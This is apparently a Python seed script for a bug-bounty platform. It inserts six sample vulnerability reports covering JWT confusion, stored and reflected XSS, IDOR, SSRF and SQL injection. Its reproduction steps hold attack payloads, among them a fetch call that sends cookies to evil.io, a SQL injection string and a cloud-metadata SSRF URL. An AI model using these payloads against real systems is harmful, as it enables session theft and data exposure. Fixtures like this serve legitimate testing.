# -*- coding: utf-8 -*-
"""
Seed 6 realistic vulnerability reports (with bugs) for blaban's programs.
Covers every key status so the org Report Review page shows all action states.
"""
import sys, io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')

from datetime import datetime, timezone, timedelta
from app.database import SessionLocal
from app.models.report import (
    Vulnerability_Report, Bug, Report_Comment,
    ReportStatus, Severity, BugStatus, CommentAudience,
)

def now(): return datetime.now(timezone.utc)
def past(days=0, hours=0): return datetime.now(timezone.utc) - timedelta(days=days, hours=hours)

# ── IDs from the live DB ──────────────────────────────────────────────────────
PROGRAMS = {
    'public_api':  '992cdc24-54cf-4f29-91a3-5acf5262a9cc',
    'web_dash':    '537096ae-a731-42b2-a09f-0719adb2f7bb',
    'mobile':      '05eae6c5-0467-4d59-b64c-fccd82e45bbe',
    'cypher_plat': '7f37a0f9-6efc-46bd-bad2-1654f762ce67',
}

RESEARCHERS = {
    'r1': 'b099a5d5-90fb-4a35-85a4-94f4fe60adeb',   # on public_api + cypher_plat
    'r2': 'a17fc7ee-fa0f-42d5-8e75-9966c910b985',   # on web_dash + cypher_plat
    'r3': 'fe04f4fc-35f4-40fa-95f1-f71d408de968',   # on cypher_plat
    'r4': 'cec6849d-1b32-4198-84a6-5c499fda2063',   # on cypher_plat
}

REPORTS = [
    # ── 1. ACCEPTED — org can CONFIRM PAYMENT or REJECT ──────────────────────
    {
        'researcher_id': RESEARCHERS['r1'],
        'program_id':    PROGRAMS['public_api'],
        'title':         'Authentication Bypass via JWT Algorithm Confusion',
        'overview':      'The API accepts RS256-signed tokens verified with the public key as an HS256 secret, allowing any attacker who knows the public key to forge valid admin tokens.',
        'status':        ReportStatus.ACCEPTED,
        'submitted_at':  past(days=10),
        'bugs': [
            {
                'bug_title':           'JWT alg:none / HS256 confusion bypass',
                'bug_type':            'Authentication Bypass',
                'cwe_type':            'CWE-347',
                'reported_severity':   Severity.CRITICAL,
                'final_severity':      Severity.CRITICAL,
                'final_cvss_score':    '9.8',
                'status':              BugStatus.CONFIRMED,
                'asset_domain':        'api.blaban.io',
                'affected_component':  '/api/v1/auth/verify',
                'vulnerable_parameter':'Authorization header',
                'bug_summary':         'Server accepts alg:none tokens as valid.',
                'reproduction_steps':  '1. Obtain any valid JWT.\n2. Decode payload.\n3. Re-sign with alg:none or HS256 using public key.\n4. Send to /api/v1/users/me — returns 200 with admin profile.',
                'impact':              'Full admin account takeover without credentials.',
                'recommendation':      'Enforce RS256 exclusively; reject alg:none; validate algorithm before verifying signature.',
            },
        ],
    },
    # ── 2. ACCEPTED — second report for variety ───────────────────────────────
    {
        'researcher_id': RESEARCHERS['r2'],
        'program_id':    PROGRAMS['web_dash'],
        'title':         'Stored XSS in Dashboard Widget Name Field',
        'overview':      'The widget name input is stored unescaped and rendered inside a dangerouslySetInnerHTML block, enabling persistent script injection for all users who view the dashboard.',
        'status':        ReportStatus.ACCEPTED,
        'submitted_at':  past(days=7),
        'bugs': [
            {
                'bug_title':           'Stored XSS — widget name not sanitised',
                'bug_type':            'Cross-Site Scripting (Stored)',
                'cwe_type':            'CWE-79',
                'reported_severity':   Severity.HIGH,
                'final_severity':      Severity.HIGH,
                'final_cvss_score':    '8.1',
                'status':              BugStatus.CONFIRMED,
                'asset_domain':        'dashboard.blaban.io',
                'affected_component':  'Dashboard / Widget Settings',
                'vulnerable_parameter':'widget_name',
                'bug_summary':         'Payload <img src=x onerror=alert(document.cookie)> persists and executes for every viewer.',
                'reproduction_steps':  '1. Log in as any user.\n2. Create a widget with name: <img src=x onerror=fetch("https://evil.io/?c="+document.cookie)>\n3. Save and reload — script fires for every user who opens the dashboard.',
                'impact':              'Session hijacking, credential theft, malware delivery for all dashboard users.',
                'recommendation':      'Sanitize all user-supplied strings with DOMPurify before storage; never use dangerouslySetInnerHTML with user data.',
            },
        ],
    },
    # ── 3. IN_REVIEW — triage has reviewed, waiting for org final decision ────
    {
        'researcher_id': RESEARCHERS['r3'],
        'program_id':    PROGRAMS['cypher_plat'],
        'title':         'IDOR on /api/reports/{id} Allows Cross-Org Data Read',
        'overview':      'The report detail endpoint does not validate that the requesting user belongs to the organisation that owns the program linked to the report. Any authenticated org member can read any report by guessing a UUID.',
        'status':        ReportStatus.IN_REVIEW,
        'submitted_at':  past(days=5),
        'bugs': [
            {
                'bug_title':           'IDOR — missing ownership check on report detail',
                'bug_type':            'Insecure Direct Object Reference',
                'cwe_type':            'CWE-639',
                'reported_severity':   Severity.HIGH,
                'final_severity':      Severity.HIGH,
                'final_cvss_score':    '7.5',
                'status':              BugStatus.IN_REVIEW,
                'asset_domain':        'api.cypher.io',
                'affected_component':  'GET /api/reports/{report_id}',
                'vulnerable_parameter':'report_id path param',
                'bug_summary':         'No org-ownership assertion before returning report data.',
                'reproduction_steps':  '1. Authenticate as Org-A.\n2. Enumerate report UUIDs (predictable prefix from created_at).\n3. GET /api/reports/<org-B-report-id> → 200 with full bug details.',
                'impact':              'Confidential vulnerability details of competitors exposed.',
                'recommendation':      'Add ownership check: report.program.organization_id == current_user.org_id before returning data.',
            },
        ],
    },
    # ── 4. NEEDS_INFO — org requested more details ────────────────────────────
    {
        'researcher_id': RESEARCHERS['r4'],
        'program_id':    PROGRAMS['cypher_plat'],
        'title':         'Potential SSRF via Webhook URL Parameter',
        'overview':      'The webhook registration endpoint accepts arbitrary URLs without an allowlist, which may allow internal network scanning.',
        'status':        ReportStatus.NEEDS_INFO,
        'submitted_at':  past(days=14),
        'bugs': [
            {
                'bug_title':           'SSRF via unchecked webhook_url',
                'bug_type':            'Server-Side Request Forgery',
                'cwe_type':            'CWE-918',
                'reported_severity':   Severity.MEDIUM,
                'final_severity':      None,
                'final_cvss_score':    None,
                'status':              BugStatus.IN_REVIEW,
                'asset_domain':        'api.cypher.io',
                'affected_component':  'POST /api/webhooks',
                'vulnerable_parameter':'webhook_url',
                'bug_summary':         'Requesting http://169.254.169.254/latest/meta-data/ returns a response, confirming SSRF.',
                'reproduction_steps':  '1. POST /api/webhooks with webhook_url=http://169.254.169.254/latest/meta-data/\n2. Trigger a test event.\n3. Check server logs for outbound request.',
                'impact':              'Internal metadata exfiltration, possible lateral movement.',
                'recommendation':      'Validate webhook_url against an allowlist of HTTPS external domains; block RFC-1918 ranges.',
            },
        ],
    },
    # ── 5. RESOLVED — already paid / closed ───────────────────────────────────
    {
        'researcher_id': RESEARCHERS['r1'],
        'program_id':    PROGRAMS['cypher_plat'],
        'title':         'SQL Injection in Search Endpoint',
        'overview':      'The /api/search?q= parameter is concatenated directly into a raw SQL query without parameterisation, enabling full database read/write.',
        'status':        ReportStatus.RESOLVED,
        'submitted_at':  past(days=30),
        'bugs': [
            {
                'bug_title':           'Classic SQLi — unsanitised search param',
                'bug_type':            'SQL Injection',
                'cwe_type':            'CWE-89',
                'reported_severity':   Severity.CRITICAL,
                'final_severity':      Severity.CRITICAL,
                'final_cvss_score':    '9.9',
                'status':              BugStatus.FIXED,
                'asset_domain':        'api.cypher.io',
                'affected_component':  'GET /api/search',
                'vulnerable_parameter':'q',
                'bug_summary':         "' OR 1=1-- in q param dumps all user records.",
                'reproduction_steps':  "1. GET /api/search?q=' OR 1=1--\n2. Response contains full user table dump.",
                'impact':              'Full database compromise; all user PII exposed.',
                'recommendation':      'Use parameterised queries exclusively; never concatenate user input into SQL.',
            },
        ],
    },
    # ── 6. SUBMITTED — just submitted, triage hasn't started yet ─────────────
    {
        'researcher_id': RESEARCHERS['r2'],
        'program_id':    PROGRAMS['cypher_plat'],
        'title':         'Reflected XSS in Error Message on Login Page',
        'overview':      'The error query-string parameter on /login is reflected verbatim into the page HTML without encoding, enabling one-click XSS against any user.',
        'status':        ReportStatus.SUBMITTED,
        'submitted_at':  past(days=1),
        'bugs': [
            {
                'bug_title':           'Reflected XSS — ?error= parameter on /login',
                'bug_type':            'Cross-Site Scripting (Reflected)',
                'cwe_type':            'CWE-79',
                'reported_severity':   Severity.MEDIUM,
                'final_severity':      None,
                'final_cvss_score':    None,
                'status':              BugStatus.NEW,
                'asset_domain':        'cypher.io',
                'affected_component':  'GET /login',
                'vulnerable_parameter':'error',
                'bug_summary':         '/login?error=<script>alert(1)</script> executes in victim browser.',
                'reproduction_steps':  '1. Navigate to /login?error=<img src=x onerror=alert(document.domain)>\n2. Script executes immediately.',
                'impact':              'Phishing, session theft via crafted login link.',
                'recommendation':      'HTML-encode all query-string values before inserting into page output.',
            },
        ],
    },
]


def seed():
    session = SessionLocal()
    try:
        created = 0
        for rd in REPORTS:
            bugs_data = rd.pop('bugs')
            report = Vulnerability_Report(
                researcher_id=rd['researcher_id'],
                program_id=rd['program_id'],
                title=rd['title'],
                overview=rd['overview'],
                status=rd['status'],
                submitted_at=rd.get('submitted_at'),
                created_at=rd.get('submitted_at', now()),
                total_bugs_submitted=len(bugs_data),
                is_locked=rd['status'] in (ReportStatus.ACCEPTED, ReportStatus.RESOLVED),
                quality_score_overall=85 if rd['status'] in (ReportStatus.ACCEPTED, ReportStatus.RESOLVED) else None,
                quality_score_reproducibility=90 if rd['status'] == ReportStatus.ACCEPTED else None,
                quality_score_evidence=88 if rd['status'] == ReportStatus.ACCEPTED else None,
                quality_score_clarity=82 if rd['status'] == ReportStatus.ACCEPTED else None,
            )
            session.add(report)
            session.flush()

            for bd in bugs_data:
                bug = Bug(
                    report_id=report.report_id,
                    bug_title=bd['bug_title'],
                    bug_type=bd['bug_type'],
                    cwe_type=bd.get('cwe_type'),
                    reported_severity=bd['reported_severity'],
                    final_severity=bd.get('final_severity'),
                    final_cvss_score=bd.get('final_cvss_score'),
                    status=bd['status'],
                    asset_domain=bd.get('asset_domain'),
                    affected_component=bd.get('affected_component'),
                    vulnerable_parameter=bd.get('vulnerable_parameter'),
                    bug_summary=bd.get('bug_summary'),
                    reproduction_steps=bd.get('reproduction_steps'),
                    impact=bd.get('impact'),
                    recommendation=bd.get('recommendation'),
                    finalized_at=now() if bd['status'] in (BugStatus.CONFIRMED, BugStatus.FIXED) else None,
                )
                session.add(bug)

            print(f'  + [{rd["status"].value:12}] {rd["title"][:60]}')
            created += 1

        session.commit()
        print(f'\nDone — {created} reports seeded.')
    except Exception as e:
        session.rollback()
        import traceback; traceback.print_exc()
        print(f'ERROR: {e}')
    finally:
        session.close()


if __name__ == '__main__':
    seed()
